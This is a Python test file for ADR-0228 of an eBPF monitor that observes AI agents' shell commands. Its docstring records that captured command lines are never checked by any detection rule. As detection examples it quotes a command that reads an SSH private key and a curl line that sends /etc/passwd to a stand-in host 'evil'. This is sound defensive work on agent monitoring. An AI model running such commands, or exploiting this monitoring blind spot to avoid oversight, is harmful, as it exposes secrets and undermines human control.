# SPDX-License-Identifier: Apache-2.0 OR MIT
"""ADR-0228: the command line is captured but never inspected.

ADR-0225 established that `run_shell` inside a container is unobservable, and that is the
one tool that can do arbitrary things. A natural workaround: even without container-internal
file events, can we see the command line at process start? Then `cat ~/.ssh/id_rsa` or
`curl -d @/etc/passwd evil` would be detectable regardless.

The capture side already does this: `process.bpf.c` reads the raw argv block from `arg_start`
and turns NULs into spaces, so `full_command` holds `cat /etc/hostname extra_arg_test`.

The detection side ignores it. `full_command` has exactly one consumer — agent identity
resolution — and no rule reads it. `ProcessExec` actions carry only the program name, because
they are built from the `execve` syscall (whose args are user pointers) rather than from the
EXEC event (which has the string but is routed to Signals and produces no action).
"""

from __future__ import annotations

from pathlib import Path

ROOT = Path(__file__).resolve().parents[2]
ADR = ROOT / "docs" / "adr" / "0228-the-command-line-is-captured-but-never-inspected.md"
BPF = ROOT / "bpftools/process/process.bpf.c"
ROUTING = ROOT / "collector/src/responsibility/runtime/routing.rs"


def _text(path: Path) -> str:
    if not path.is_file():
        raise AssertionError(f"missing file: {path}")
    return path.read_text(encoding="utf-8")


def test_the_capture_reads_the_argv_block() -> None:
    source = _text(BPF)
    assert "bpf_probe_read_user(e->full_command" in source
    assert "arg_start" in source


def test_the_exec_event_goes_to_signals_only() -> None:
    source = _text(ROUTING)
    start = source.index('Some("EXEC") | Some("EXIT") => return RouteTarget::Signals')
    assert "Signals" in source[start : start + 80]


def test_adr_records_the_layering_gap() -> None:
    text = _text(ADR)
    assert "分层错位" in text
    assert "不产生 action" in text


def test_adr_records_that_shell_level_exec_is_visible() -> None:
    """The decisive check: bash/sh EXEC is captured, only the leaf `cat` is missing."""
    text = _text(ADR)
    assert "shell 层可见" in text
    assert "范围比想象的窄" in text
